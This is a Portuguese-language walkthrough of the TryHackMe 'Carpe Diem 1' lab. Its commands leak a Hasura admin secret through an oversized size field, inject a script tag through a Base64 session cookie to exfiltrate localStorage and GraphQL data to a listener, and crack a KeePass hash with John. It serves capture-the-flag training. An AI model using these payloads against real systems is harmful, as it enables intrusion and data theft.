# Carpe Diem 1

Sala: [Carpe Diem 1](https://tryhackme.com/room/carpediem1) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie somente a **Lab Machine** e conecte a Kali local à VPN. Os caminhos `scripts/` abaixo pressupõem que você executa os comandos a partir da pasta deste guia. Na configuração em que a VPN roda no Windows e a Kali está no WSL, use `--interface eth0` nas chamadas de `curl` para alcançar a instância pela rota do Windows; se sua VPN roda na própria Kali, retire essa opção. Substitua os endereços abaixo pelos da sua sessão:

```bash
IP='<IP_DA_LAB_MACHINE>'
VPN_IP='<SEU_IP_DA_VPN>'
PORT=18083
URL='http://c4rp3d13m.net'
RESOLVE="c4rp3d13m.net:80:$IP"
nmap -sT -Pn -sV -p80,111 "$IP"
curl --interface eth0 --resolve "$RESOLVE" -fsS "$URL/" > index.html
```

O HTML da página inicial contém um formulário de comprovante de pagamento. O JavaScript envia `POST /proof/` com JSON `{"size":42,"proof":"..."}` e bloqueia no navegador carteiras que não tenham 42 caracteres alfanuméricos minúsculos. Use `curl` para examinar o endpoint sem ficar preso à validação do navegador. O arquivo pedido na sala fica em `/downloads/Database.carp`; a página `/downloads/` também fornece o programa Linux de descriptografia.

Para receber resultados do navegador interno do laboratório, use um listener **no IP da VPN**. Se a VPN está no Windows, execute o [listener PowerShell](scripts/carpe_diem_listener.ps1) em outro terminal e aponte `-ScriptPath` para um `payload.js` acessível pelo Windows:

```powershell
.\scripts\carpe_diem_listener.ps1 -BindAddress '<SEU_IP_DA_VPN>' `
  -Port 18083 -ScriptPath 'C:\caminho\para\payload.js'
```

Se a VPN está na Kali, `python3 -m http.server 18083 --bind "$VPN_IP"` no diretório de `payload.js` também serve o script e registra as requisições. No Windows com Kali em WSL, **não** use o endereço `eth0` da Kali como callback: ele é do NAT local. O servidor PowerShell mostra as linhas de requisição, incluindo `/data?...`, e serve o conteúdo atual de `payload.js` a cada acesso.

## Tarefa 1, pergunta 1 - What is flag 1?

O campo `size` de `/proof/` controla o tamanho de uma resposta binária. Envie um valor maior que o texto de `proof`, salve a resposta e filtre as strings legíveis. A memória não inicializada da aplicação revela um cabeçalho `x-hasura-admin-secret` e o endereço interno `/v1/graphql/`. Na versão examinada, `size=4096` foi suficiente:

```bash
PROOF=$(python3 -c 'import secrets,string; print("".join(secrets.choice(string.ascii_lowercase+string.digits) for _ in range(42)))')
printf '{"size":4096,"proof":"%s"}' "$PROOF" | \
  curl --interface eth0 --resolve "$RESOLVE" -fsS \
    -H 'Content-Type: application/json' --data-binary @- \
    -o leak.bin "$URL/proof/"
strings leak.bin | grep -E 'x-hasura-admin-secret|graphql'
```

O cookie `session` do portal é o IP do visitante codificado em Base64. Ao trocar o valor por uma tag HTML codificada em Base64, essa tag aparece sem escape em um painel interno visitado por um navegador automatizado. O [payload da primeira flag](scripts/carpe_diem_flag1.js) lê o `localStorage` desse painel e faz uma requisição GET ao listener. Prepare uma cópia substituindo o IP e a porta:

```bash
sed -e "s/__VPN_IP__/$VPN_IP/g" -e "s/__PORT__/$PORT/g" \
  scripts/carpe_diem_flag1.js > payload.js
TAG="<script src='http://$VPN_IP:$PORT/payload.js'></script>"
SESSION=$(printf '%s' "$TAG" | base64 -w0)
curl --interface eth0 --resolve "$RESOLVE" -fsS -o /dev/null \
  -c cookies1.txt -H "Cookie: session=$SESSION" "$URL/"

PROOF=$(python3 -c 'import secrets,string; print("".join(secrets.choice(string.ascii_lowercase+string.digits) for _ in range(42)))')
curl --interface eth0 --resolve "$RESOLVE" -fsS -o /dev/null \
  -b cookies1.txt -H 'Content-Type: application/json' \
  --data "{\"size\":42,\"proof\":\"$PROOF\"}" "$URL/proof/"
```

Use o **mesmo nome de host** `c4rp3d13m.net` no GET e no POST: o cookie salvo por `curl` pertence a esse domínio. `--resolve` aponta apenas esse nome para o IP temporário, sem editar `/etc/hosts`. Quando o painel processar o comprovante, o listener receberá `/payload.js` e depois `/data?store=...`. Decodifique a parte após `store=` com `urllib.parse.unquote`; o JSON contém `flag1`. Um callback pode aparecer mais de uma vez.

Resposta: `THM{So_...}`

## Tarefa 1, pergunta 2 - What is flag 2?

O segredo exposto na primeira etapa permite consultar o Hasura **a partir do navegador interno**, que alcança `192.168.150.10:8080`. O [payload GraphQL](scripts/carpe_diem_graphql.js) consulta apenas os registros cujo nome de arquivo contém `Database` e envia a resposta ao mesmo listener. Substitua `__HASURA_SECRET__` pelo segredo lido do vazamento e atualize `payload.js`:

```bash
SECRET='<SEGREDO_HASURA_DA_SUA_INSTANCIA>'
sed -e "s/__VPN_IP__/$VPN_IP/g" -e "s/__PORT__/$PORT/g" \
  -e "s/__HASURA_SECRET__/$SECRET/g" \
  scripts/carpe_diem_graphql.js > payload.js
```

O painel pode não reprocessar uma entrada com o mesmo valor de `session`. Faça uma **nova tag**, alterando o texto sem mudar o endereço do script (no teste, um espaço antes de `>` bastou), e repita o GET seguido do POST com uma nova prova:

```bash
TAG="<script src='http://$VPN_IP:$PORT/payload.js' ></script>"
SESSION=$(printf '%s' "$TAG" | base64 -w0)
curl --interface eth0 --resolve "$RESOLVE" -fsS -o /dev/null \
  -c cookies2.txt -H "Cookie: session=$SESSION" "$URL/"
PROOF=$(python3 -c 'import secrets,string; print("".join(secrets.choice(string.ascii_lowercase+string.digits) for _ in range(42)))')
curl --interface eth0 --resolve "$RESOLVE" -fsS -o /dev/null \
  -b cookies2.txt -H 'Content-Type: application/json' \
  --data "{\"size\":42,\"proof\":\"$PROOF\"}" "$URL/proof/"
```

O listener deve mostrar `status=200&graph=...`. Decodifique a parte após `graph=` como URL e leia a propriedade `data.victims[0].key` do registro `Database.kbxd`. Essa chave, na sua instância, é a entrada do programa fornecido pela sala. Baixe os dois arquivos do próprio laboratório:

```bash
curl --interface eth0 --resolve "$RESOLVE" -fsS \
  -o Database.carp "$URL/downloads/Database.carp"
curl --interface eth0 --resolve "$RESOLVE" -fsS \
  -o decrypt_linux_amd64 "$URL/downloads/decrypt_linux_amd64"
chmod u+x decrypt_linux_amd64
KEY='<CHAVE_BASE64_DO_REGISTRO_DATABASE>'
./decrypt_linux_amd64 "$KEY" Database.carp Database.kdbx
chmod u+r Database.kdbx.decrypt
file Database.kdbx.decrypt
```

A ordem dos três argumentos do programa é **chave Base64, arquivo criptografado e nome base do arquivo de saída**. O resultado deve ser um banco KeePass KDBX. O programa cria o arquivo sem permissão de leitura para o proprietário, por isso o `chmod u+r` antes de `file`.

Extraia o hash do KeePass e use o dicionário RockYou disponível na Kali. Se ele está compactado, transmita-o ao John sem expandir 130 MB no disco:

```bash
keepass2john Database.kdbx.decrypt > keepass.hash
gzip -dc /usr/share/wordlists/rockyou.txt.gz | \
  john --stdin --format=keepass keepass.hash
john --show --format=keepass keepass.hash
```

Abra o banco com a senha descoberta. Uma opção sem interface gráfica é instalar `pykeepass` em um ambiente virtual temporário e ler a entrada intitulada `THM`; seu campo de senha contém a segunda flag:

```bash
python3 -m venv .venv
.venv/bin/pip install pykeepass
.venv/bin/python - <<'PY'
from getpass import getpass
from pykeepass import PyKeePass

db = PyKeePass('Database.kdbx.decrypt', password=getpass('Senha KeePass: '))
entry = db.find_entries(title='THM', first=True)
print(entry.password)
PY
```

Confirme as duas respostas na sala, encerre a Lab Machine e o listener e apague os arquivos temporários de análise (incluindo a cópia do banco e a senha em qualquer anotação local).

Resposta: `THM{You...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [carpe_diem_listener.ps1](scripts/carpe_diem_listener.ps1) | Serve `payload.js` no IP da VPN do Windows e registra as chamadas de retorno. |
| [carpe_diem_flag1.js](scripts/carpe_diem_flag1.js) | Lê o `localStorage` do painel interno e envia a primeira prova ao listener. |
| [carpe_diem_graphql.js](scripts/carpe_diem_graphql.js) | Consulta a chave da vítima no Hasura interno e envia o JSON ao listener. |
